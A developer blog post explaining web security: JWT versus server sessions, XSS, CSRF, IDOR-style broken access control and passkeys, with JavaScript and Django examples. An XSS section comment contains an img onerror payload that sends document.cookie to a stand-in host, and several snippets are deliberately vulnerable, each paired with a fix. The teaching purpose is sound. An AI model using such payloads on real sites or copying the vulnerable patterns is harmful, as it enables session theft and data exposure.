---
title: "Web Security for Developers in 2026: JWT vs Sessions, XSS, CSRF & Passkeys"
slug: "web-security-jwt-sessions-xss-csrf-passkeys-2026"
description: "A practical 2026 web security guide for developers: JWT vs server sessions, HttpOnly cookies vs localStorage, XSS, CSRF, Broken Access Control (OWASP A01), and Passkeys (WebAuthn) with working JavaScript and Django examples."
excerpt: "Most web security tutorials throw acronyms at you and stop. This practical 2026 guide explains JWT vs sessions, why localStorage tokens get stolen via XSS, how CSRF works, OWASP Broken Access Control, and how Passkeys fit in—with real JavaScript and Python code."
author: "Veeresh Bashetti"
date: "2026-12-16"
lastModified: "2026-12-16"
category: "tech"
tag: "security"
emoji: "🔐"
gradient: "from-[#060B14] to-[#0B2533]"
readingTime: "16 min read"
meta: "16 min read · 16 December 2026 · Checked against OWASP Top 10:2025 & MDN WebAuthn, sources linked"
featured: true
image: "https://www.veereshbashetti.com/images/web-security-jwt-sessions-xss-csrf-passkeys-2026.webp"
imageAlt: "Web Security 2026 Guide: JWT vs Sessions, XSS, CSRF, and Passkeys thumbnail with security shield, JWT key, and fingerprint icons"
authorUrl: "https://www.veereshbashetti.com/about"
canonicalUrl: "https://www.veereshbashetti.com/blog/web-security-jwt-sessions-xss-csrf-passkeys-2026"

tags:
  - Web Security
  - JWT
  - Sessions
  - XSS
  - CSRF
  - Passkeys
  - WebAuthn
  - OWASP
  - Backend
  - 2026

seo:
  title: "Web Security for Developers (2026): JWT vs Sessions, XSS, CSRF & Passkeys"
  description: "Master web app security in 2026: JWT vs cookie sessions, XSS & CSRF protection, OWASP Broken Access Control, and WebAuthn Passkeys with JavaScript and Django code."
  focusKeyword: "web security for developers"
  keywords:
    - web security for developers
    - jwt vs sessions 2026
    - httponly cookie vs localstorage
    - xss vs csrf explained
    - owasp broken access control
    - passkeys webauthn javascript
    - express cookie session security
    - django csrf security
    - web authentication best practices 2026
  robots: "index, follow, max-image-preview:large, max-snippet:-1, max-video-preview:-1"
  canonical: "https://www.veereshbashetti.com/blog/web-security-jwt-sessions-xss-csrf-passkeys-2026"
  locale: "en_IN"
  inLanguage: "en_IN"
  articleSection: "Technology"
  publishedTime: "2026-12-16T00:00:00+05:30"
  modifiedTime: "2026-12-16T00:00:00+05:30"
  og:
    type: "article"
    siteName: "Veeresh Bashetti"
    title: "Web Security for Developers (2026): JWT vs Sessions, XSS, CSRF & Passkeys"
    description: "JWT vs sessions, HttpOnly cookies, XSS, CSRF, Broken Access Control, and Passkeys explained with practical JavaScript and Django code."
    image: "https://www.veereshbashetti.com/images/web-security-jwt-sessions-xss-csrf-passkeys-2026.webp"
    imageAlt: "Web Security 2026 Guide: JWT vs Sessions, XSS, CSRF, and Passkeys"
    url: "https://www.veereshbashetti.com/blog/web-security-jwt-sessions-xss-csrf-passkeys-2026"
  twitter:
    card: "summary_large_image"
    title: "Web Security for Developers (2026): JWT vs Sessions, XSS, CSRF & Passkeys"
    description: "Practical web security for full-stack developers: auth, cookies, XSS, CSRF, OWASP A01, and Passkeys."
    image: "https://www.veereshbashetti.com/images/web-security-jwt-sessions-xss-csrf-passkeys-2026.webp"
    imageAlt: "Web Security 2026 Guide: JWT vs Sessions, XSS, CSRF, and Passkeys"
  schema:
    types:
      - Article
      - FAQPage
      - BreadcrumbList
    articleType: "TechArticle"
    about:
      - "Web Security"
      - "Authentication"
      - "OWASP"

takeaways:
  - "Never store long-lived JWTs in localStorage; any XSS script or compromised npm package can read localStorage and steal the token."
  - "For most web apps, server-side sessions in an HttpOnly, Secure, SameSite=Lax cookie are simpler, revocable, and safer than stateless JWTs."
  - "XSS (injecting scripts) and CSRF (tricking a browser into sending cookies) are different attacks with different defenses: escape/sanitize output for XSS, and use SameSite + CSRF tokens for CSRF."
  - "Broken Access Control (OWASP Top 10:2025 A01) happens when you check who a user is (401) but forget to check whether they own the record (403)."
  - "Passkeys (built on WebAuthn Level 3) are phishing-resistant because credentials are cryptographically bound to your domain origin."

faqs:
  - q: "Should I use JWT or server sessions for a new web app in 2026?"
    a: "Use server-side sessions stored in an HttpOnly, Secure, SameSite=Lax cookie for standard web apps and dashboards. You can revoke a session instantly on logout or password reset. Use short-lived JWTs only when you need stateless verification across separate microservices or third-party APIs."
  - q: "Why is storing JWTs in localStorage dangerous?"
    a: "Any JavaScript running on your page—including a malicious third-party script or an XSS payload—can call localStorage.getItem('token') and send it to an attacker. An HttpOnly cookie cannot be read by JavaScript at all."
  - q: "Does SameSite=Lax protect against all CSRF attacks?"
    a: "SameSite=Lax blocks browsers from sending cookies on cross-site POST/PUT/DELETE requests, which stops most classic CSRF attacks. You should still keep state-changing actions out of GET routes and use CSRF tokens for high-sensitivity forms or legacy browsers."
  - q: "What is Broken Access Control (OWASP A01)?"
    a: "Broken Access Control is when an authenticated user accesses or modifies another user's data—for example, changing /api/orders/1042 to /api/orders/1043 because the backend checked that the user is logged in, not that they own order 1043."
  - q: "Are Passkeys ready for production in 2026?"
    a: "Yes. WebAuthn Level 3 is a W3C Recommendation (August 2026) and passkeys are supported across Chrome, Edge, Safari, and Firefox. Use established server libraries like SimpleWebAuthn (Node) or py_webauthn (Python) rather than implementing binary parsing yourself."
---

# Web Security for Developers in 2026: JWT vs Sessions, XSS, CSRF & Passkeys

**Published:** December 16, 2026 · **16 min read** · By [Veeresh Bashetti](https://www.veereshbashetti.com/about)

---

## Why Most Developers Learn Web Security Backwards

When you build your first full-stack app, security usually looks like a checklist you paste at the end: add a login route, return a JWT, drop it in `localStorage`, and move on. Everything works in Postman, so it feels done.

Then you deploy, and real-world bugs show up that tutorials never warned you about: a user changes an ID in the URL and sees someone else's invoice, a markdown comment executes JavaScript, or a user logs out and their stolen token still works for 7 days.

This guide covers the **five core pillars of web security for developers** in 2026—**Sessions vs JWT**, **XSS**, **CSRF**, **Broken Access Control (OWASP A01)**, and **Passkeys (WebAuthn)**—with plain JavaScript and Python examples you can actually use.

---

## 1. JWT vs Server Sessions: Where Should Auth State Live?

Every login system has to answer one question: *after a user logs in once, how does the server recognize them on the next 50 requests?*

You have two main options:

### Option A: Server-Side Sessions (Best for Most Web Apps)

1. User logs in with email/password or a passkey.
2. Server creates a random session ID, stores `{ userId, role, expiresAt }` in Redis or your database, and sends the session ID back in an **`HttpOnly` cookie**.
3. Browser automatically sends that cookie on every request.
4. On logout or password change, the server deletes the session row—**access is revoked immediately**.

```javascript
// Express (Node.js) — setting a secure session cookie
res.cookie("sid", sessionId, {
  httpOnly: true,   // JavaScript (document.cookie) CANNOT read this
  secure: true,     // Sent only over HTTPS
  sameSite: "lax",  // Blocks cross-site POSTs from sending the cookie
  maxAge: 1000 * 60 * 60 * 24 * 7, // 7 days
});
```

### Option B: Stateless JWTs (Best for Microservices & Mobile/Third-Party APIs)

A **JSON Web Token (JWT)** packs `{ sub: userId, exp: ... }` into a signed string. The server doesn't need a database lookup to verify the signature—which is great for distributed APIs, but comes with one huge catch: **you cannot easily revoke a JWT before it expires**.

| Feature | Cookie + Server Session | Stateless JWT (Short-Lived) |
| :--- | :--- | :--- |
| **Instant logout / revoke** | Yes (delete from DB/Redis) | No (until expiry, unless you add a blocklist) |
| **XSS token theft** | Protected if `HttpOnly` | Exposed if stored in `localStorage` |
| **CSRF risk** | Needs `SameSite` / CSRF token | None if sent in `Authorization` header |
| **Best use case** | React/Next/Django web apps | Service-to-service APIs, OAuth access tokens |

**The Golden Rule:** Even if you use JWTs, **never store long-lived tokens in `localStorage`**. Put them in an `HttpOnly`, `Secure`, `SameSite=Lax` cookie, or keep access tokens in memory only for a few minutes with an `HttpOnly` refresh cookie. If you want to inspect how JWT payloads look under the hood, you can paste a test token into my free browser-side [JWT Decoder on ScanYourTool](https://scanyourtool.com) (nothing leaves your device).

---

## 2. XSS (Cross-Site Scripting): Stopping Injected JavaScript

**XSS** happens when an attacker tricks your site into executing their JavaScript inside another user's browser. Once their script runs on your origin, it can read `localStorage`, hijack forms, or make API calls as that user.

### The Classic React / JS Trap

React escapes text inside `{userInput}` automatically, which prevents most accidental XSS. The danger creeps in when developers bypass that protection:

```javascript
// DANGEROUS: If bio contains <img src=x onerror="fetch('https://evil.test?c='+document.cookie)">
function UserBio({ bio }) {
  return <div dangerouslySetInnerHTML={{ __html: bio }} />;
}
```

And another sneaky trap in 2026: **unvalidated `javascript:` links** in user-submitted Markdown or profile URLs:

```javascript
// DANGEROUS if websiteUrl is "javascript:alert(1)"
<a href={websiteUrl}>Visit Website</a>

// SAFE: Always allow only http: and https: URLs
function safeHref(rawUrl) {
  try {
    const parsed = new URL(rawUrl);
    return parsed.protocol === "https:" || parsed.protocol === "http:"
      ? parsed.href
      : "#";
  } catch {
    return "#";
  }
}
```

### Three Rules That Stop 99% of XSS

1. **Never use `innerHTML` or `dangerouslySetInnerHTML`** on untrusted input. If you must render HTML, sanitize it first with `DOMPurify` (or use a safe Markdown renderer without raw HTML enabled).
2. **Validate URL schemes** (`http:` / `https:`) before rendering user links.
3. **Add a Content-Security-Policy (CSP) header** on your server so even if an inline script slips in, the browser refuses to execute it.

---

## 3. CSRF (Cross-Site Request Forgery): Stopping Forged Browser Requests

People often confuse XSS and CSRF. Here is the one-line difference:
- **XSS** = attacker runs JavaScript *inside* your site.
- **CSRF** = attacker's *other* website tricks the victim's browser into sending a request to your site—and the browser helpfully attaches your site's cookies automatically.

Imagine your bank has a `POST /api/transfer` endpoint that only checks your session cookie. If you visit `evil-site.com`, a hidden HTML form on that page can submit a `POST` to `yourbank.com/api/transfer`, and your browser attaches your cookie!

### How to Stop CSRF Cleanly

1. **Set `SameSite=Lax` (or `Strict`) on every auth cookie.** Modern browsers will not send `SameSite=Lax` cookies on cross-site `POST`, `PUT`, or `DELETE` requests.
2. **Never mutate data in `GET` requests.** If `GET /api/delete-account` deletes an account, `SameSite=Lax` won't save you because top-level `GET` navigations *do* send `Lax` cookies!
3. **Use framework CSRF tokens** for cookie-authenticated forms—for example, Django's built-in `CsrfViewMiddleware` (which I also flag as a must-keep in [5 Common Django Mistakes Beginners Make](/blog/5-django-mistakes-i-made-as-a-beginner)).

```python
# Django view — never disable @csrf_exempt on cookie-authenticated endpoints
from django.http import JsonResponse
from django.views.decorators.http import require_POST

@require_POST
def update_email(request):
    if not request.user.is_authenticated:
        return JsonResponse({"error": "Unauthorized"}, status=401)
    # Django automatically verifies the X-CSRFToken header / csrfmiddlewaretoken here
    new_email = request.POST.get("email", "").strip()
    request.user.email = new_email
    request.user.save(update_fields=["email"])
    return JsonResponse({"ok": True})
```

---

## 4. Broken Access Control (OWASP A01): Authentication ≠ Authorization

According to the **OWASP Top 10:2025** (the current release heading into 2026), **Broken Access Control (A01)** is still the **#1 web security risk**, appearing in virtually every large-scale testing dataset.

Why? Because developers check **who** the user is (authentication, HTTP `401`), but forget to check **what** they are allowed to touch (authorization, HTTP `403`). If you want a deeper breakdown of `401` vs `403` and other API responses, see [HTTP Status Codes Explained with Real Code Examples](/blog/every-http-status-code-explained-with-real-examples).

Look at this classic **IDOR (Insecure Direct Object Reference)** bug:

```javascript
// VULNERABLE: Checks login, but ANY logged-in user can read ANY invoice!
app.get("/api/invoices/:id", requireLogin, async (req, res) => {
  const invoice = await db.invoices.findOne({ id: req.params.id });
  if (!invoice) return res.status(404).json({ error: "Not found" });
  return res.json(invoice);
});

// SECURE: Scope the database query by BOTH the invoice ID and the logged-in user
app.get("/api/invoices/:id", requireLogin, async (req, res) => {
  const invoice = await db.invoices.findOne({
    id: req.params.id,
    ownerId: req.user.id,
  });
  if (!invoice) return res.status(404).json({ error: "Not found" });
  return res.json(invoice);
});
```

Notice how clean that fix is: **enforce ownership directly in the database query**, not in frontend UI code. Hiding an "Edit" button in React is UI convenience—not security. (For more on designing clean API boundaries, see [Types of APIs and Their Use Cases](/blog/types-of-apis-and-their-use-cases-explained).)

---

## 5. Passkeys & WebAuthn in 2026: Passwordless That Stops Phishing

Passwords get leaked, reused, and phished. SMS OTPs get SIM-swapped. That is why **Passkeys**—built on the **Web Authentication API (WebAuthn Level 3)**, which became a W3C Recommendation in August 2026—are now supported across Chrome, Edge, Safari, and Firefox.

### Why Passkeys Are Different

- **Public-key cryptography:** Your server stores only the user's **public key**. The private key never leaves the user's device (or synced password manager like iCloud Keychain / Google Password Manager).
- **Phishing-resistant by design:** The browser cryptographically binds every signature to the exact domain origin (`https://yourapp.com`). Even if a user is tricked onto `https://y0urapp-login.com`, their passkey will refuse to sign.

In plain browser JavaScript, triggering a passkey sign-in looks like this:

```javascript
async function signInWithPasskey() {
  // 1. Ask your backend for a one-time random challenge
  const res = await fetch("/api/auth/passkey/login-options", { method: "POST" });
  const options = await res.json();

  // 2. Convert base64url challenge & credential IDs to ArrayBuffers (or use @simplewebauthn/browser)
  const credential = await navigator.credentials.get({
    publicKey: {
      challenge: base64UrlToBuffer(options.challenge),
      rpId: window.location.hostname,
      userVerification: "preferred",
    },
  });

  // 3. Send the signed assertion back to your server to verify
  await fetch("/api/auth/passkey/verify", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(serializeCredential(credential)),
  });
}
```

**Production tip:** Never write raw CBOR/COSE binary verification yourself. Use battle-tested libraries like `@simplewebauthn/server` + `@simplewebauthn/browser` in Node.js, or `py_webauthn` in Python/Django.

---

## 5 Common Security Traps to Avoid

1. **Trusting client-side checks:** Checking `if (user.role === "admin")` in React only hides UI; attackers call your API directly with `curl`. Always enforce permissions on the server.
2. **Long-lived JWTs in `localStorage`:** Treat `localStorage` as public to any script on the page. Use `HttpOnly` cookies for session state.
3. **Leaving `DEBUG = True` or verbose stack traces in production:** Stack traces leak file paths, library versions, and database column names.
4. **Hardcoding secrets in `.env` committed to Git:** Add `.env` to `.gitignore` and rotate any key that ever touches commit history.
5. **Forgetting rate limiting on `/login` and `/forgot-password`:** Without rate limits, attackers can brute-force passwords or spam OTPs cheaply.

---

## Recommended Learning Order

If you are building your first production web app in 2026, apply these in order:

1. **Start with `HttpOnly`, `Secure`, `SameSite=Lax` cookie sessions** instead of hand-rolling JWTs in `localStorage`.
2. **Audit every API route for ownership (`ownerId: req.user.id`)** so you don't ship an OWASP A01 Broken Access Control bug.
3. **Lock down XSS & CSRF**—escape output, validate `http:`/`https:` URLs, and keep mutations out of `GET` endpoints.
4. **Add Passkeys as an upgrade** using `SimpleWebAuthn` or `py_webauthn` once your core session flow is solid.

*(Also, if you want to modernize your frontend UI without adding risky third-party scripts, check out [Modern CSS in 2026: 8 Features That Replace JavaScript](/blog/modern-css-features-that-replace-javascript-2026).)*

---

## Official Sources & References

- [OWASP Top 10:2025 — A01 Broken Access Control](https://top10.owasp.org/2025/A01_2025-Broken_Access_Control/)
- [MDN Web Docs: Web Authentication API (WebAuthn)](https://developer.mozilla.org/en-US/docs/Web/API/Web_Authentication_API)
- [MDN Web Docs: Passkeys](https://developer.mozilla.org/en-US/docs/Web/Security/Authentication/Passkeys)
- [MDN Web Docs: Using HTTP Cookies (`HttpOnly`, `Secure`, `SameSite`)](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies)
- [Django Documentation: Cross Site Request Forgery Protection](https://docs.djangoproject.com/en/stable/ref/csrf/)
